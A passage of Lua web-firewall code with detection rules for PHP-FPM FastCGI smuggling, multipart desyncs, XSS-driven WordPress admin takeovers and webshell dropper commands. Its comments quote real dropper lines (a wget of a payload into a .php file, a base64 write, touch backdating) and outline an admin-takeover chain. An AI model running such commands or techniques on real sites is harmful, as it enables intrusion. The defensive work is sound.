  if lower(uri or ""):find("/xmlrpc%.php$") then return true end
  headers = headers or {}
  local ref = url_host(header_string(headers["referer"] or headers["Referer"]))
  local org = url_host(header_string(headers["origin"] or headers["Origin"]))
  local host = request_host(headers, req_host)
  if host ~= "" and (same_site(ref, host) or same_site(org, host)) then return true end
  if not ref and not org then
    local sfs = hdr_lower(headers, "sec-fetch-site", "Sec-Fetch-Site")
    if sfs == "same-origin" or sfs == "same-site" then return true end
  end
  for name, v in pairs(headers) do
    local n = lower(tostring(name))
    if (n:find("signature", 1, true) or n:find("api%-?key$")
        or (n:find("^x%-.*token$") and not n:find("[cx]srf")))
       and header_string(v) ~= "" then
      return true
    end
  end
  return false
end

function _M.detect_cve_php_upload_progress(method, body, headers, req_host)
  if method ~= "post" or not body or body == "" then return nil end
  headers = headers or {}
  local ct_raw = php_content_type(headers)
  if php_media_type(ct_raw) ~= "multipart/form-data" then return nil end
  local _, names = php_multipart_parse(body, ct_raw)
  if not names[UPLOAD_PROGRESS_NAME] then return nil end
  local host = request_host(headers, req_host)
  local ref_raw = header_string(headers["referer"] or headers["Referer"])
  local org_raw = header_string(headers["origin"] or headers["Origin"])
  local ref, org = url_host(ref_raw), url_host(org_raw)
  -- A script forges a Referer as easily as anything else, and PHP2Shell's
  -- scanner did (94.26.104.67, a same-site Referer, 2026-10-21). A browser
  -- also sends Fetch Metadata on every request (Chrome 76+, Firefox 90+,
  -- Safari 16.4+): a same-site one without it is not a browser's form.
  local sfs = hdr_lower(headers, "sec-fetch-site", "Sec-Fetch-Site")
  if host ~= "" then
    if ref == host or org == host then
      if sfs == "same-origin" or sfs == "same-site" then return "SAME_SITE" end
      return "NO_FETCH_METADATA"
    end
    if sfs == "same-site" and (same_site(ref, host) or same_site(org, host)) then return "SAME_SITE" end
    -- Referrer-Policy no-referrer (or same-origin, from a sibling host): no
    -- Referer and Origin "null".
    if (sfs == "same-origin" or sfs == "same-site") and not ref and org_raw and lower(org_raw) == "null" then return "SAME_SITE" end
  end
  if ref or org then return "XSITE" end
  return "NO_REFERER"
end

-- Rules 10031 / 10032 / 10033 — the request shapes of three php-src
-- advisories published 2026-11-19 (fixed in 8.2.36 / 8.3.37 / 8.4.28 /
-- 8.5.13). Logonly burn-in 2026-11-21..28, then block with the ban held
-- (the tags noted below stay logonly, forced in cfm_waf.lua). Sources: the advisory texts (no fix commit or PoC was
-- published with them) and, for what PHP accepts, php-src PHP-8.3
-- main/fastcgi.c (fcgi_read_request), main/rfc1867.c and
-- sapi/fpm/fpm/fpm_main.c. None of them is a substitute for the PHP update.
--
--   10031 CVE-2026-129289 (GHSA-qc49-hpvq-g2w6), "PHP-FPM request smuggling
--         through an unread HTTP request body": on a backend connection the
--         front end keeps open (nginx fastcgi_keep_conn, Apache enablereuse,
--         LSAPI), a malformed multipart body stops PHP's parser and "a FastCGI
--         message placed at the appropriate body offset" is read as the next
--         request, which sets SCRIPT_FILENAME, REMOTE_ADDR and
--         PHP_ADMIN_VALUE (allow_url_include / auto_prepend_file=php://input).
--         Read from the raw POST body, any content type:
--           FCGI_BEGIN_REQUEST  a BEGIN_REQUEST record as fcgi_read_request
--                               accepts it (any version >= 1, request id and
--                               reserved byte; content length 8; role 1-3)
--                               followed by a PARAMS record header;
--           FCGI_PARAMS         a length-prefixed SCRIPT_FILENAME /
--                               PATH_TRANSLATED (its fallback in
--                               init_request_info) / PHP_ADMIN_VALUE (15
--                               bytes: length byte 0x0F) or REMOTE_ADDR (0x0B).
--         Not PHP_VALUE on its own: its length byte (9) is a TAB, so
--         tab-indented text would match; a working payload names a script
--         (SCRIPT_FILENAME or PATH_TRANSLATED), which is keyed on.
--   10032 CVE-2026-129496 (GHSA-gr4f-wgx5-jpfv): the advisory's FPM
--         code-execution proof used an HTTP Basic Authorization header
--         "larger than nginx's default per-header limit" (8 KB), which this
--         edge's large_client_header_buffers (64 KB) lets through.
--         BASIC_OVERSIZE for HTTP Basic, OVERSIZE for any other scheme,
--         with the value's length (`:len=N`).
--   10033 CVE-2026-129289's first leg, for the class of parser desyncs: a
--         multipart body that leaves bytes PHP never reads.
--           GARBLED_STOP        a part with a Content-Disposition but neither
--                               name nor filename ends the parse, and more
--                               than one read buffer (FILLUNIT, 5120 bytes)
--                               of content follows it (closing delimiter and
--                               whitespace ignored): PHP certainly leaves it
--                               unread. `:rest=trunc` when the edge holds
--                               only part of the body (body_was_cut: the
--                               32 KB cap reached, or Content-Length past it);
--           GARBLED_STOP_SMALL  the same with a smaller rest: PHP may still
--                               leave part of it unread (it refills from
--                               wherever its last read left off), so it is
--                               recorded apart, never dropped;
--           NO_BOUNDARY         no boundary parameter: PHP parses nothing
--                               (mostly broken clients: a noise baseline);
--           BOUNDARY_TOO_LARGE  a boundary PHP refuses ("Boundary too
--                               large", over FILLUNIT - 4 bytes), or up to 2
--                               bytes shorter: PHP takes those, but reads
--                               them unlike every reader here.
--         A body with no boundary line at all is NOT tagged: PHP reads it to
--         its end (an empty FormData, JSON labelled multipart).
-- LSAPI (most of this fleet) frames its requests in its own packets, not
-- FastCGI records: 10031 sees only the FastCGI form, so on an LSAPI node an
-- LSAPI-shaped attempt leaves only 10033's trace. An LSAPI leg needs its
-- format from lsapidef.h / lsapilib, never from memory.
-- Known gaps (for any promotion): only the first waf_body_max_len bytes
-- (32 KB) are read, and the attacker chooses where PHP stops, so a garbled
-- part or a FastCGI record past the window is not seen; POST only, while an
-- app that half-reads php://input exposes PUT / PATCH bodies the same way.

-- (Fields, not locals: this chunk is at LuaJIT's 200-local limit.)
_M.PHP2611 = {}
-- A FastCGI name-value pair is <name length><value length><name><value>, the
-- value length one byte (< 128) or four (high bit set).
_M.PHP2611.FCGI_PARAM_NAMES = { "SCRIPT_FILENAME", "PATH_TRANSLATED", "PHP_ADMIN_VALUE", "REMOTE_ADDR" }
function _M.PHP2611.fcgi_param(b)
  for _, nm in ipairs(_M.PHP2611.FCGI_PARAM_NAMES) do
    local len, pos = #nm, 1
    while true do
      local s = b:find(nm, pos, true)
      if not s then break end
      if (s > 2 and b:byte(s - 2) == len and b:byte(s - 1) < 128) or
         (s > 5 and b:byte(s - 5) == len and b:byte(s - 4) >= 128) then
        return true
      end
      pos = s + 1
    end
  end
  return false
end
-- A BEGIN_REQUEST record as fcgi_read_request reads it: header = version
-- (>= 1), type 1, request id (2), content length 0x0008, padding, reserved;
-- body = role (2 bytes: 0, then 1-3), flags, 5 reserved; and the next record,
-- 16 bytes + padding on, a PARAMS record (type 4) of any version >= 1.
-- Anchored on the plain "\0\8" of the content length (text, JSON and
-- urlencoded bodies carry no NUL, so they cost one find); each candidate is
-- checked by hand.
function _M.PHP2611.fcgi_begin(b)
  local pos = 5
  while true do
    local z = b:find("\0\8", pos, true)
    if not z then return false end
    local s = z - 4 -- the record's first byte
    if s >= 1 and b:byte(s) >= 1 and b:byte(s + 1) == 1 and b:byte(s + 8) == 0 then
      local role = b:byte(s + 9)
      if role and role >= 1 and role <= 3 then
        local nx = s + 16 + b:byte(s + 6)
        local v, t = b:byte(nx), b:byte(nx + 1)
        if v and v >= 1 and t == 4 then return true end
      end
    end
    pos = z + 1
  end
end

function _M.detect_cve_php_fpm_smuggle(body)
  if not body or #body < 10 then return nil end
  if _M.PHP2611.fcgi_begin(body) then return "FCGI_BEGIN_REQUEST" end
  if _M.PHP2611.fcgi_param(body) then return "FCGI_PARAMS" end
  return nil
end

-- 10032: nginx's default large_client_header_buffers is 4 8k: a header line
-- (name, ": ", value, CRLF) that does not fit one 8 KB buffer is refused.
_M.PHP2611.NGINX_DEFAULT_HEADER_LINE = 8192
function _M.detect_cve_php_oversized_auth(headers)
  local raw = (headers or {})["authorization"] or (headers or {})["Authorization"]
  -- A repeated header arrives as a table: every line is its own header line.
  local vals = type(raw) == "table" and raw or { raw }
  for _, v in ipairs(vals) do
    if type(v) == "string" and #"Authorization: " + #v + 2 > _M.PHP2611.NGINX_DEFAULT_HEADER_LINE then
      local tag = lower(v):find("^%s*basic%s") and "BASIC_OVERSIZE" or "OVERSIZE"
      return tag .. ":len=" .. #v
    end
  end
  return nil
end

-- 10033: multipart_parse's own walk (one pass, PHP's default upload limit).
function _M.detect_cve_php_multipart_desync(method, body, headers)
  if method ~= "post" or not body or not body:find("%S") then return nil end
  headers = headers or {}
  local ct_raw = php_content_type(headers)
  if php_media_type(ct_raw) ~= "multipart/form-data" then return nil end
  local bnd = php_mp_boundary(ct_raw)
  if not bnd then return "NO_BOUNDARY" end
  -- PHP refuses more than MP_FILLUNIT - 4 bytes; 2 fewer here, because at 5115
  -- and 5116 its read buffer grows past MP_FILLUNIT and it finds a part inside
  -- a file cancelled at MAX_FILE_SIZE where no reader here or in cfm-edge does
  if #bnd > MP_FILLUNIT - 6 then return "BOUNDARY_TOO_LARGE" end
  local stat = {}
  multipart_parse(body, ct_raw, nil, nil, MP_MAX_FILE_UPLOADS, stat)
  if stat.stop ~= "garbled" then return nil end
  -- The rest after the stop, less trailing whitespace and a closing
  -- delimiter: by index, with a byte loop (a %s+$ gsub is quadratic on a long
  -- whitespace run that does not end the body).
  local e = #body
  while e >= stat.at and body:byte(e) <= 32 do e = e - 1 end
  local close = "--" .. bnd .. "--"
  if e - #close + 1 >= stat.at and body:sub(e - #close + 1, e) == close then
    e = e - #close
    while e >= stat.at and body:byte(e) <= 32 do e = e - 1 end
  end
  -- A body the edge holds only in part (cut at waf_body_max_len, or a
  -- Content-Length past what it holds): the rest is larger than what is seen
  -- here. Checked BEFORE the empty-rest return: whitespace or a closing
  -- delimiter filling the window must not hide a payload past it.
  if body_was_cut(body, headers) then return "GARBLED_STOP:rest=trunc" end
  local rest = e - stat.at + 1
  if rest <= 0 then return nil end
  -- Past one FILLUNIT the rest is certainly left unread; under it, it may
  -- be too (PHP refills its 5120-byte buffer from wherever its last read
  -- left off), so it is tagged apart (and stays logonly).
  if rest > MP_FILLUNIT then return "GARBLED_STOP:rest=" .. rest end
  return "GARBLED_STOP_SMALL:rest=" .. rest
end

-- Rule 503 — a WordPress privileged admin action that did not come from its own
-- form (logonly). A stored XSS needs no exploit to own a site: the script runs
-- in an administrator's browser and uses that session's cookie and nonces. On
-- tophair.gr (2026-10-06) staff opened an order carrying the PixelYourSite
-- payload and, within five seconds, their own browser fetched user-new.php and
-- plugin-install.php for the nonces, POSTed user-new.php (a new administrator)
-- and update.php?action=upload-plugin (a backdoor plugin as a ZIP) — every
-- request with the ORDER SCREEN as its Referer. Nothing in those requests looks
-- like an attack except where they came from.
--
-- WordPress sends these actions only from their own screen, by a navigation:
--   * FROM:<screen> — a same-host Referer whose admin screen is not the
--     form's (or a front-end page: FROM:front). Two months of titan's access
--     logs (545 files, 2026-09/10): user-new.php 53 from user-new.php, 1 other;
--     upload-plugin 332 from plugin-install.php, 1 none, 1 other; users.php 108
--     and upload-theme 13, all from their own screen. The two others were the
--     tophair attack. A missing Referer (Referrer-Policy no-referrer) is no
--     signal on a form, and a cross-host one is left to the nonce.
--   * SCRIPT / FRAME — Sec-Fetch-Dest `empty` (fetch / XHR) or `iframe`. A
--     script can set a same-origin Referer with fetch() or drop it with a meta
--     referrer policy, but it cannot set Fetch Metadata.
--   * CROSS_SITE — Sec-Fetch-Site cross-site.
--   * NO_ACTIVATION — a document navigation (Sec-Fetch-Mode navigate, Dest
--     document) without Sec-Fetch-User: a form.submit() no click started.
--   * NONCE_SCRAPE:<screen> / NONCE_FRAME:<screen> — a GET of a screen that
--     hands out one of these nonces by fetch / XHR, or into an iframe (the
--     browser loads them as documents; only plugin-install.php's
--     plugin-information thickbox is an iframe, so it is not checked there).
--     The tophair script fetched two of them first.
-- The legs (docs/waf.md "Rule 503" lists them): the user screens (create,
-- edit, profile, delete/remove, the role change WordPress sends as a GET of
-- users.php's own form, multisite site-users.php), core's General settings
-- (options.php option_page=general: registration, default role), update.php
-- upload / install / activate (POST, or the GETs that install a package or a
-- wordpress.org slug), plugin activation (Fetch Metadata only: "Activate"
-- links sit on themes' and plugins' own pages), the file editor (its form and
-- admin-ajax), admin-ajax plugin install / activate, and cookie-authenticated
-- REST writes to users, application passwords and plugins (always XHR: the
-- Referer decides, and a missing or bare-origin one counts as NO_REFERER — a
-- WordPress admin page sends strict-origin-when-cross-origin; a spoofed
-- Referer is a residual). Any Sec-Fetch-Dest but document is a page's script
-- or markup (FRAME when framed). REST is routed as WordPress routes it: every
-- rest_route field, any spelling PHP registers, before the /wp-json/ path;
-- case-insensitive, after untrailingslashit, `$` before a final newline; a
-- GET under _method / X-HTTP-Method-Override is a write.
-- Fields are read as PHP registers them (php_request_fields), any value
-- rather than PHP's last: the project's rule (a trailing duplicate past
-- max_input_vars is a decoy PHP never saw), and an over-read here only logs a
-- request no browser sends. The screen follows the FIRST /wp-admin/ and is cut
-- at its `.php` (PATH_INFO). Only with a WordPress login cookie: without one
-- WordPress refuses the action anyway.
-- An enumeration is never complete (four review rounds kept finding routes to
-- the same outcomes): this detects the kill chain as it is run, it does not
-- seal WordPress. docs/waf.md "Rule 503" lists the known residuals.
--
-- Logonly through its burn-in. The client IP is the victim's (the staff
-- member's browser), never the attacker's: a promotion to block must hold the
-- autoblock for this rule (HoldAutoblock), and a hit means the site already
-- holds a stored payload somewhere an administrator just opened.
-- Endpoint legs. `from` = the screens WordPress sends it from (absent:
-- Fetch Metadata only); `xhr` = always fetch/XHR, so the Referer decides.
local XSC = {}  -- rule 503's tables and helpers (one module local: LuaJIT caps a chunk at 200)
XSC.leg = {
  user_new       = { tag = "USER_NEW",       from = { ["user-new.php"] = true } },
  users          = { tag = "USERS",          from = { ["users.php"] = true } },
  users_role     = { tag = "USERS_ROLE",     from = { ["users.php"] = true } },
  user_edit      = { tag = "USER_EDIT",      from = { ["user-edit.php"] = true } },
  profile        = { tag = "PROFILE",        from = { ["profile.php"] = true, ["user-edit.php"] = true } },
  site_users     = { tag = "SITE_USERS",     from = { ["site-users.php"] = true } },
  options_general = { tag = "OPTIONS_GENERAL", from = { ["options-general.php"] = true } },
  upload_plugin  = { tag = "UPLOAD_PLUGIN",  from = { ["plugin-install.php"] = true, ["update.php"] = true } },
  upload_theme   = { tag = "UPLOAD_THEME",   from = { ["theme-install.php"] = true, ["update.php"] = true } },
  -- A POST to update.php whose action the edge did not see (past the body
  -- window): update.php takes uploads only.
  upload         = { tag = "UPLOAD",         from = { ["plugin-install.php"] = true, ["theme-install.php"] = true, ["update.php"] = true } },
  install_plugin = { tag = "INSTALL_PLUGIN", from = { ["plugin-install.php"] = true } },
  install_theme  = { tag = "INSTALL_THEME",  from = { ["theme-install.php"] = true, ["themes.php"] = true } },
  activate       = { tag = "ACTIVATE" },
  file_editor_form = { tag = "FILE_EDITOR",  from = { ["theme-editor.php"] = true, ["plugin-editor.php"] = true } },
  file_editor    = { tag = "FILE_EDITOR",    from = { ["theme-editor.php"] = true, ["plugin-editor.php"] = true }, xhr = true },
  ajax_plugin    = { tag = "AJAX_PLUGIN",    from = { ["plugins.php"] = true, ["plugin-install.php"] = true }, xhr = true },
  rest_users     = { tag = "REST_USERS",     from = {}, xhr = true },
  rest_app_pw    = { tag = "REST_APP_PASSWORD", xhr = true,
                     from = { ["profile.php"] = true, ["user-edit.php"] = true, ["authorize-application.php"] = true } },
  rest_plugins   = { tag = "REST_PLUGINS",   from = { ["plugins.php"] = true, ["plugin-install.php"] = true }, xhr = true },
}
XSC.users_delete = { dodelete = true, doremove = true }
XSC.promote = { promote = true }
XSC.user_new_actions = { adduser = true, createuser = true }
XSC.site_users_actions = { newuser = true, adduser = true, promote = true, remove = true }
XSC.update = { ["upload-plugin"] = XSC.leg.upload_plugin, ["upload-theme"] = XSC.leg.upload_theme,
               ["install-plugin"] = XSC.leg.install_plugin, ["install-theme"] = XSC.leg.install_theme,
               ["activate-plugin"] = XSC.leg.activate }
XSC.activate_actions = { activate = true, ["activate-selected"] = true }
XSC.ajax = { ["edit-theme-plugin-file"] = XSC.leg.file_editor,
             ["install-plugin"] = XSC.leg.ajax_plugin, ["activate-plugin"] = XSC.leg.ajax_plugin }
-- Screens holding a nonce for one of the legs; true = also never framed by
-- WordPress (plugin-install.php is, for tab=plugin-information only).
XSC.nonce_pages = {
  ["user-new.php"] = true, ["users.php"] = true, ["user-edit.php"] = true, ["profile.php"] = true,
  ["site-users.php"] = true, ["plugins.php"] = true, ["plugin-install.php"] = true, ["theme-install.php"] = true,
  ["theme-editor.php"] = true, ["plugin-editor.php"] = true, ["options-general.php"] = true,
}
XSC.rest_write = { post = true, put = true, patch = true, delete = true }
-- Busy core admin screens: real files Apache serves itself, never rewritten to
-- index.php, so no REST route runs there. (A path under /wp-admin/ that is no
-- file is rewritten to index.php, which serves ?rest_route=.)
XSC.core_screens = {
  ["post.php"] = true, ["post-new.php"] = true, ["edit.php"] = true, ["admin.php"] = true, ["index.php"] = true,
  ["upload.php"] = true, ["async-upload.php"] = true, ["admin-post.php"] = true, ["admin-ajax.php"] = true,
  ["load-scripts.php"] = true, ["load-styles.php"] = true, ["edit-tags.php"] = true, ["term.php"] = true,
  ["nav-menus.php"] = true, ["widgets.php"] = true, ["customize.php"] = true, ["site-editor.php"] = true,
  ["options.php"] = true, ["themes.php"] = true, ["update-core.php"] = true, ["media-new.php"] = true,
}
-- Sec-Fetch-Dest of a request a page's own script or markup sent, not a
-- navigation: a framed load (FRAME) or anything else (SCRIPT: fetch/XHR
-- `empty`, and `<img>`, `<script>`, `<link>`… — a GET via new Image() is a
-- request WordPress's forms never make).
XSC.frame_dest = { iframe = true, frame = true, object = true, embed = true }
-- Account fields of a /wp/v2/users/me write, as a JSON or form KEY.
XSC.account_keys = { "email", "password", "roles", "username" }

-- The admin screen of a LOWERCASED path: what follows the FIRST "/wp-admin/"
-- (WordPress's $pagenow takes the first; PATH_INFO may hold another),
-- without the multisite "network/" and "user/" prefixes (same forms), cut
-- after its `.php` (Apache's AcceptPathInfo runs user-new.php/x as
-- user-new.php). "/wp-admin/" itself is index.php. nil off wp-admin.
function XSC.screen(lpath)
  local s = lpath:match("^.-/wp%-admin/(.*)$")
  if not s then return nil end
  s = s:gsub("^network/", ""):gsub("^user/", "")
  s = s:match("^([^/]-%.php)") or s
  if s == "" then s = "index.php" end
  return s
end

-- A screen as it may appear in a reason tag: a short, plain token.
function XSC.token(s)
  return (s:gsub("[^%w%._%-/]", "_")):sub(1, 48)
end

function XSC.any_value(f, name, set)
  for _, v in ipairs(f[name] or {}) do
    local hit = set[lower((v:gsub("\r", "")))]
    if hit then return hit end
  end
  return nil
end
function XSC.any_action(f, set) return XSC.any_value(f, "action", set) end

-- The leg of an admin screen request, by screen and fields; any method where
-- WordPress reads the action from $_REQUEST (several work by GET). fields()
-- parses lazily. nil for a screen with no leg.
function XSC.leg_of(method, screen, fields)
  local L = XSC.leg
  if screen == "users.php" then
    local f = fields()
    if f.changeit or f.changeit2 or XSC.any_action(f, XSC.promote) then return L.users_role end
    if XSC.any_action(f, XSC.users_delete) then return L.users end
    return method == "post" and L.users or nil
  elseif screen == "user-new.php" then
    if method == "post" or XSC.any_action(fields(), XSC.user_new_actions) then return L.user_new end
  elseif screen == "user-edit.php" then
    if method == "post" then return L.user_edit end
  elseif screen == "profile.php" then
    if method == "post" then return L.profile end
  elseif screen == "site-users.php" then
    if method == "post" or XSC.any_action(fields(), XSC.site_users_actions) then return L.site_users end
  elseif screen == "options.php" then
    -- Only core's General settings (users_can_register, default_role,
    -- new_admin_email); plugin settings pages post here from admin.php.
    if method == "post" and XSC.any_value(fields(), "option_page", { general = true }) then return L.options_general end
  elseif screen == "update.php" then
    return XSC.any_action(fields(), XSC.update) or (method == "post" and L.upload or nil)
  elseif screen == "plugins.php" then
    if XSC.any_action(fields(), XSC.activate_actions) then return L.activate end
  elseif screen == "theme-editor.php" or screen == "plugin-editor.php" then
    if method == "post" then return L.file_editor_form end
  elseif screen == "admin-ajax.php" then
    if method == "post" then return XSC.any_action(fields(), XSC.ajax) end
  end
  return nil
end

-- The REST leg of one route candidate, as WordPress dispatches it:
-- untrailingslashit (every trailing / or \), then `@^route$@i` — PCRE's `$`
-- also matches before one final newline. /wp/v2/users/me is the block
-- editor's and wc-admin's preferences store (persisted_preferences,
-- woocommerce_meta): only a write naming an account field counts there.
function XSC.rest_leg(route, sensitive)
  local r = (lower(route):match("^.*[^/\\]") or ""):gsub("\n$", "")
  local L = XSC.leg
  if r:find("^/wp/v2/users/[^/]+/application%-passwords") then return L.rest_app_pw end
  if r == "/wp/v2/users" or r:find("^/wp/v2/users/%d+$") then return L.rest_users end
  if r == "/wp/v2/users/me" then return sensitive() and L.rest_users or nil end
  if r == "/wp/v2/plugins" or r:find("^/wp/v2/plugins/") then return L.rest_plugins end
  return nil
end

-- An account field named as a KEY (a JSON key, or a form field) in the
-- decoded surface, not a value that merely mentions one.
function XSC.names_account_field(nab)
  for _, k in ipairs(XSC.account_keys) do
    if nab:find(k, 1, true) and (nab:find('"' .. k .. '"%s*:') or nab:find("^" .. k .. "=") or nab:find("[&?]" .. k .. "=")
       or nab:find("[&?]" .. k .. "%[")) then
      return true
    end
  end
  return false
end

function _M.detect_wp_admin_cross_screen(method, uri, args, body, headers, cookie, req_host, get_fields, get_nab)
  -- The login cookie first: nearly all traffic is anonymous. A plain find, no
  -- lowercased copy of the whole header: the cookie is the one WordPress set
  -- in the victim's browser, always named in lowercase.
  if not cookie or cookie == "" or not cookie:find("wordpress_logged_in_", 1, true) then return nil end
  local u = lower(uri or "")
  local screen = XSC.screen(u)
  local json_path = not screen and u:match("^.-/wp%-json(/.*)$")
  -- ?rest_route= (or rest.route, rest[route, an encoded name: PHP decodes
  -- them all) needs a query or a body that names a route; a cheap raw look
  -- first, the parse decides.
  local function may_name_route()
    local a, b = args or "", body or ""
    if a == "" and b == "" then return false end
    -- The decoded, lowercased args+body the earlier rules already built
    -- (memoized by cfm_waf.check): PHP decodes field names, so an encoded
    -- letter cannot hide the word there. A standalone caller has none: the
    -- raw word, or any escape at all.
    if get_nab then return has(get_nab(), "route") end
    return a:find("route", 1, true) or a:find("%", 1, true) or b:find("route", 1, true) or b:find("%", 1, true)
  end
  if not screen and not json_path and not may_name_route() then return nil end
  headers = headers or {}
  local _f
  local function fields()
    if not _f then _f = request_fields(method, args, body, headers, get_fields) end
    return _f
  end
  local dest = hdr_lower(headers, "sec-fetch-dest", "Sec-Fetch-Dest")
  local scripted = dest ~= "" and dest ~= "document"

  local ep
  if screen then
    -- admin-ajax carries every logged-in user's heartbeat: parse its fields
    -- only when the decoded surface holds one of the actions checked there.
    if screen == "admin-ajax.php" then
      if method ~= "post" then return nil end
      -- Every XSC.ajax action holds "plugin" (the Lua test pins it).
      if not field_gate_open(method, args, body, headers, get_nab and get_nab(), "plugin", true) then return nil end
    end
    ep = XSC.leg_of(method, screen, fields)
    if not ep and method == "get" then
      local frame_ok = XSC.nonce_pages[screen]
      if frame_ok ~= nil and scripted
         and not has(hdr_lower(headers, "sec-purpose", "Sec-Purpose"), "prefetch") then
        if not XSC.frame_dest[dest] then return "NONCE_SCRAPE:" .. XSC.token(screen) end
        -- WordPress frames plugin-install.php for plugin information only.
        if not (screen == "plugin-install.php"
                and XSC.any_value(fields(), "tab", { ["plugin-information"] = true })) then
          return "NONCE_FRAME:" .. XSC.token(screen)
        end
      end
      return nil
    end
  end
  if not ep then
    if screen and XSC.core_screens[screen] then return nil end
    -- REST. WordPress prefers $_GET / $_POST rest_route over the permalink
    -- (and serves it from a path its rewrite sends to index.php, even one
    -- under /wp-admin/), and a GET under _method or X-HTTP-Method-Override
    -- is a write. Every candidate is tested (any value: a trailing duplicate
    -- past max_input_vars is a decoy PHP never saw).
    if not json_path and not may_name_route() then return nil end
    local f = fields()
    local write = XSC.rest_write[method]
      or XSC.rest_write[hdr_lower(headers, "x-http-method-override", "X-HTTP-Method-Override")]
      or XSC.any_value(f, "_method", XSC.rest_write)
    if not write then return nil end
    local function sensitive()
      local nab = (get_nab and get_nab()) or lower((args or "") .. "&" .. (body or ""))
      return XSC.names_account_field(nab)
    end
    for _, r in ipairs(f.rest_route or {}) do
      ep = XSC.rest_leg(r, sensitive)
      if ep then break end
    end
    if not ep and json_path then ep = XSC.rest_leg(json_path, sensitive) end
    if not ep then return nil end
  end

  if not ep.xhr and scripted then
    return ep.tag .. (XSC.frame_dest[dest] and ":FRAME" or ":SCRIPT")
  end

  local site = hdr_lower(headers, "sec-fetch-site", "Sec-Fetch-Site")
  if ep.from then
    local host = request_host(headers, req_host)
    local ref_raw = header_string(headers["referer"] or headers["Referer"])
    -- A bare origin (Referrer-Policy origin / strict-origin: "https://host/",
    -- never a query) names no screen. On a form it is no signal, like a
    -- missing Referer; an XHR leg from a WordPress admin page carries the full
    -- URL (strict-origin-when-cross-origin), so there it counts as missing.
    local bare = ref_raw == ""
    if host ~= "" and url_host(ref_raw) == host then
      local path, query = ref_raw:match("^%a[%w+.%-]*://[^/?#]*([^?#]*)(%??)")
      if (path == nil or path == "" or path == "/") and query ~= "?" then
        bare = true
      else
        local from = XSC.screen(lower(path ~= "" and path or "/"))
        if not from then return ep.tag .. ":FROM:front" end
        if not ep.from[from] then return ep.tag .. ":FROM:" .. XSC.token(from) end
      end
    end
    if ep.xhr and bare and site == "same-origin" then return ep.tag .. ":NO_REFERER" end
  end

  if site == "cross-site" then return ep.tag .. ":CROSS_SITE" end
  if not ep.xhr and hdr_lower(headers, "sec-fetch-mode", "Sec-Fetch-Mode") == "navigate" and dest == "document"
     and hdr_lower(headers, "sec-fetch-user", "Sec-Fetch-User") == "" then
    return ep.tag .. ":NO_ACTIVATION"
  end
  return nil
end

-- Rule 331 — a shell command that writes an executable file into the site or
-- backdates one (logonly). The tophair.gr webshell (2026-10-08, a WPCode
-- snippet serving a file manager and a terminal at /?dark&term=1) wrote its
-- droppers with commands POSTed in a form field, and rules 310-317 read the
-- query string only: a replay of `wget -q https://kaye1337.pages.dev/stfu/m.jpg
-- -O wp-admin/css/colors/midnight/colors.php`, `curl -o x.php URL`,
-- `echo <b64> | base64 -d > x.php` and `touch -d '2025-07-10 20:39' g.php` in a
-- POST body matched nothing. This reads the decoded args AND body.
--
-- Fires on a command at a command position (the start of a value; after
-- `;` `|` `&&` `` ` `` `$(` or a newline; inside a JSON value or sh -c '…';
-- behind an absolute path or a prefix word such as sudo / nohup) that:
--   * FETCH_TO_EXEC — wget / curl with its output (-O, -o, --output,
--     --output-document; or curl -O of a URL ending in one) going to an
--     executable name; "-O -" is stdout (the wp-cron line), not a file;
--   * REDIRECT_TO_EXEC — echo / printf / cat / base64 / xxd / wget / curl /
--     perl / python / php / openssl / gzip output redirected (> or >>) to an
--     executable name, or a tee to one;
--   * TOUCH_BACKDATE — touch -d / -t / -r / --date / --reference before its
--     first operand: the mtime backdating that made g.php look a year old.
-- Executable: rule 401's PHP set (.php[0-9]*, .phtm[l], .pht, .phar), .inc,
-- .htaccess, .user.ini. Form values never carry these; a tutorial pasted into
-- a comment, or staff saving a how-to post, could, which is why it starts
-- logonly. Family WAF_RCE (autoblock-armed for block hits only).
-- Limits (docs/waf.md "Rule 331"): a command is read for 4 KB, 32 words and
-- 256 special bytes, at most 64 commands per verb a request; a verb or name
-- hidden by shell quoting or variables is not seen.
local SHW = {}  -- rule 331's tables and helpers (one module local: LuaJIT caps a chunk at 200)
SHW.fetchers = { wget = true, curl = true }
SHW.writers = { echo = true, printf = true, cat = true, base64 = true, xxd = true, wget = true, curl = true,
                perl = true, python = true, python3 = true, php = true, openssl = true, gzip = true, gunzip = true }
-- The verbs, searched one by one with a plain find: a class-pattern scan of the
-- whole surface costs ~20 ns a byte in LuaJIT (400 us on a 19 KB page-builder
-- body), a plain find a few us. tee writes its operands (… | base64 -d | tee x.php).
SHW.verbs = { "wget", "curl", "touch", "tee", "echo", "printf", "cat", "base64", "xxd", "perl", "python",
              "python3", "php", "openssl", "gzip", "gunzip" }
-- Words that run the word after them as a command (sudo wget …).
SHW.prefix = { sudo = true, nohup = true, env = true, exec = true, command = true, busybox = true,
               nice = true, time = true, xargs = true }
-- Bytes that open a command: = ; | & ` and newline. '(' only as "$(", ':' only
-- before a JSON value's quote (at_command), never bare: "usage: echo" is prose.
SHW.sep = { [61] = true, [59] = true, [124] = true, [38] = true, [96] = true, [10] = true, [13] = true }
-- Blanks: space, tab, VT, FF and '+' (a form-encoded space).
SHW.blank = { [32] = true, [9] = true, [11] = true, [12] = true, [43] = true }
-- The byte before a verb that can begin a command position: the cheap first
-- test, before at_command's loop. A letter (sudo wget, a JSON \n) is tested in scan.
SHW.lead = { [34] = true, [39] = true, [40] = true, [47] = true }
for b in pairs(SHW.sep) do SHW.lead[b] = true end
for b in pairs(SHW.blank) do SHW.lead[b] = true end
-- Byte classes at_command reads back over, each for a bounded length: a word
-- before the verb (a prefix, or an assignment's value), an assignment's name,
-- the directory of an absolute path to the verb.
function SHW.class(chars)
  local c = {}
  for i = 1, #chars do c[chars:byte(i)] = true end
  for b = 48, 57 do c[b] = true end
  for b = 97, 122 do c[b] = true end
  for b = 65, 90 do c[b] = true end
  return c
end
SHW.word, SHW.name, SHW.path = SHW.class("_./:,@%-"), SHW.class("_"), SHW.class("_./-")
-- Read back from k over bytes in class cls, at most cap of them.
function SHW.back(t, k, cls, cap)
  local stop = k - cap
  while k > stop and k > 0 and cls[t:byte(k)] do k = k - 1 end
  return k
end

-- Is a shell word (an output path or a URL) an executable file name? The PHP
-- extensions are rule 401's / 10001's set (_cve_sfl_has_exec_ext: .php[0-9]*,
-- .phtm[l], .pht, .phar), plus .inc, .htaccess and .user.ini.
function SHW.is_exec(tok)
  if not tok or tok == "" then return false end
  tok = tok:gsub("^[\"']+", ""):match("^.*[^\"';,)}%]]") or ""
